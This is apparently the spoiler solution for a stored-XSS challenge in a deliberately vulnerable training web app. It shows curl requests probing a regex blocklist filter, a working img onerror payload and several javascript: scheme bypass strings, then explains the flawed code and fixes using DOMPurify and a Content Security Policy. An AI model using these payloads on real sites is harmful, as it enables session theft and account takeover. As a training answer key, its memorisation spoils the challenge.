# Diving in the box (`stored-xss-player-bio`) — SPOILER

> [!WARNING]
> Spoiler: this is the full solution. Try the in-app hints first.

**Difficulty:** 2★ · **Category:** xss · **OWASP:** A05:2025 · **CWE:** CWE-79 (Improper Neutralization of Input During Web Page Generation)

## Goal

Save a player bio that runs JavaScript in the browser of anyone who opens that player's page. Bios are a community wiki: any logged-in manager may edit any player's bio, and the editor now accepts "basic HTML formatting". The site promises that scripts are filtered out.

Keep the payload harmless. `alert(document.domain)` is the traditional proof: it shows that your code runs on the site's origin, and nothing more.

## Walkthrough

All requests use the API at `http://127.0.0.1:3000` (the full stack; use `:3001` for `npm run dev`, and `http://127.0.0.1:5173` for the pages). The example uses player 21, Jayden Fairclough. Any player works.

1. Register a manager and keep the token:

   ```bash
   TOKEN=$(curl -s http://127.0.0.1:3000/api/auth/register \
     -H 'Content-Type: application/json' \
     -d '{"username":"diver","email":"diver@example.test","password":"diving-in-1","locale":"en"}' \
     | jq -r .token)
   ```

2. **Recon: is the bio HTML?** Open the player page, expand *Edit the biography* and read the help text: "Basic HTML formatting allowed". Save `<p><strong>Quick</strong> and <em>clever</em>.</p>` and the page shows bold and italic text, not tags. The bio is injected into the page as HTML. Formatting HTML is legitimate use and does not solve the challenge.

3. **Probe the filter with the obvious payload.** It is removed:

   ```bash
   curl -s -X PUT http://127.0.0.1:3000/api/players/21/bio \
     -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
     -d '{"bio":{"en":"Fast.<script>alert(document.domain)</script>"}}' | jq .bio.en
   ```

   ```json
   "Fast."
   ```

   A `javascript:` link loses its scheme too:

   ```bash
   curl -s -X PUT http://127.0.0.1:3000/api/players/21/bio \
     -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
     -d '{"bio":{"en":"<a href=\"javascript:alert(document.domain)\">Highlights</a>"}}' | jq .bio.en
   ```

   ```json
   "<a href=\"alert(document.domain)\">Highlights</a>"
   ```

   So the filter knows about two things. The question is what it doesn't know about.

4. **Use an event handler instead.** Many elements run an attribute's code when an event fires. An image with a source that cannot load fires `error` straight away:

   ```bash
   curl -s -X PUT http://127.0.0.1:3000/api/players/21/bio \
     -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
     -d '{"bio":{"en":"Lightning quick.<img src=\"x\" onerror=\"alert(document.domain)\">"}}' | jq .bio.en
   ```

   ```json
   "Lightning quick.<img src=\"x\" onerror=\"alert(document.domain)\">"
   ```

   The payload is stored unchanged and the challenge flips to solved. Open `http://127.0.0.1:5173/players/21` (or `:3000` for the full stack) in another browser or a private window, logged in or not, and the alert pops up with `127.0.0.1`. Every visitor gets the same.

   Other ways past the same filter: an upper- or mixed-case scheme (`<a href="JavaScript:alert(document.domain)">`), an entity-encoded one (`&#106;avascript:`), or letting the single pass rebuild the word it removes (`javajavascript:script:`). Links need a click; the `onerror` image needs nothing.

   You may notice that sneaking a `<script>` element past the filter (for example by nesting one inside another) counts as a solve but shows no alert. React inserts the bio with `innerHTML`, and browsers never execute `<script>` elements inserted that way. The markup is still stored XSS: any other page, export or e-mail that renders the bio as HTML would run it.

5. **Impact.** The script runs with the full authority of whoever views the page. RedCard! keeps the session's JWT in `localStorage`, which any script on the origin can read. A real attacker would not show an alert: the bio would quietly read the token of every manager who opens a popular player's page and send it to a server they control, giving them those accounts until the tokens expire. It could also act as the victim directly: list players for sale, make transfers, edit more bios so the payload spreads. `HttpOnly` cookies would keep the token itself out of reach, but the script could still make requests as the victim, which is why the fix is to stop the script from running at all.

## Why it works

Two mistakes add up. The first is in `apps/api/src/lib/sanitize-bio.ts`, which the bio route calls through `bioText()` in `apps/api/src/routes/players.ts` before storing the text:

```ts
const SCRIPT_BLOCK = /<script\b[^>]*>[\s\S]*?<\/script\s*>/gi;

// VULN(stored-xss-player-bio): a blocklist, not an allow-list (CWE-79 / A05:2025). ...
export function sanitizeBio(html: string): string {
  return html.replace(SCRIPT_BLOCK, '').replaceAll('javascript:', '');
}
```

It is a **blocklist**: it removes the two dangerous things its author thought of and keeps everything else. HTML has dozens of ways to run script (event-handler attributes on almost every element, `javascript:` URLs in several attributes, `<iframe srcdoc>`, `<object>`, SVG…), and browsers accept many spellings of each (any letter case, entities, whitespace and control characters inside the scheme). A filter that tries to list the bad inputs loses that race. Doing it with regular expressions over a string, instead of parsing the HTML the way a browser does, makes it worse.

The second is in `apps/web/src/pages/PlayerDetailPage.tsx`, where the stored bio goes into the page as raw HTML:

```tsx
// VULN(stored-xss-player-bio): the community-edited bio is "rich text" and is
// injected as raw HTML. ...
<div className="bio-text" dangerouslySetInnerHTML={{ __html: bio }} />
```

React escapes everything you render as text, which is why the rest of the SPA (notes, scout chat, Sporting Director reports) is safe. `dangerouslySetInnerHTML` turns that protection off on purpose, and the name is the warning. Because the bio is stored and shown to every visitor, this is **stored** (persistent) XSS: the attacker saves it once, and it runs for everyone who opens the page, with no link to click.

There is also no Content Security Policy, so nothing in the browser stops inline event handlers from running.

## How to fix it

Pick the simplest option that meets the feature.

1. **Render the bio as text.** If formatting isn't essential, drop the HTML feature and let React escape it, as the original code did:

   ```tsx
   <p className="bio-text">{bio || t('player.noBio')}</p>
   ```

   Lightweight formatting can come from a Markdown renderer configured to escape raw HTML.

2. **If you need HTML, use an allow-list sanitizer** that parses the markup and keeps only what is allowed. [DOMPurify](https://github.com/cure53/DOMPurify) is the usual choice in the browser (or on the server through jsdom):

   ```tsx
   import DOMPurify from 'dompurify';

   const BIO_POLICY = {
     ALLOWED_TAGS: ['b', 'i', 'em', 'strong', 'p', 'br', 'ul', 'li', 'a'],
     ALLOWED_ATTR: ['href'],
     ALLOWED_URI_REGEXP: /^(?:https?:|\/)/i,
   };

   <div className="bio-text" dangerouslySetInnerHTML={{ __html: DOMPurify.sanitize(bio, BIO_POLICY) }} />
   ```

   Sanitize right before rendering, where you know the output context. Sanitizing on the server as well is fine, but don't rely on it alone: stored data outlives sanitizer bugs, and other clients may render it differently.

3. **Add a Content Security Policy** as defence in depth, e.g. `Content-Security-Policy: default-src 'self'; script-src 'self'; object-src 'none'; base-uri 'none'`. Without `'unsafe-inline'`, inline event handlers and `javascript:` URLs don't run even if some markup slips through.

General guidance:

- Encode output for its context by default; treat every raw-HTML escape hatch (`dangerouslySetInnerHTML`, `innerHTML`, `v-html`) as a security review item.
- Never build sanitizers from blocklists or regular expressions. Use a maintained, parser-based allow-list sanitizer.
- Keep session tokens out of reach of scripts (`HttpOnly`, `Secure`, `SameSite` cookies) to limit the damage of any XSS that does get through.

## References

- OWASP Top 10:2025 — A05 Injection: <https://owasp.org/Top10/2025/>
- CWE-79: Improper Neutralization of Input During Web Page Generation ('Cross-site Scripting'): <https://cwe.mitre.org/data/definitions/79.html>
- PortSwigger Web Security Academy — Stored XSS: <https://portswigger.net/web-security/cross-site-scripting/stored>
- OWASP Cheat Sheet Series — Cross Site Scripting Prevention: <https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html>
- DOMPurify: <https://github.com/cure53/DOMPurify>
